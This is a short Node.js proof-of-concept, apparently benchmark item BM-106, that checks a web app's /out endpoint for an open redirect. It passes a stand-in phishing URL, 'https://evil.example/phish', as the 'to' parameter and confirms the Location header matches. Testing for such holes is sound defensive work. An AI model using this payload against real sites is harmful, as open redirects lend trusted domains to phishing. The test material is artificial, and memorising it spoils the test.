'use strict';

const poc = require('./lib/common');

// BM-106: open redirect in /out (the redirect is observed, never followed).
poc.run(async function () {
  const target = 'https://evil.example/phish';
  const res = await poc.request('GET', '/out?' + poc.query({ to: target }));
  const where = String(res.headers.location || '');
  poc.finish(res.status >= 300 && res.status < 400 && where === target, 'status ' + res.status + ', location ' + where);
});
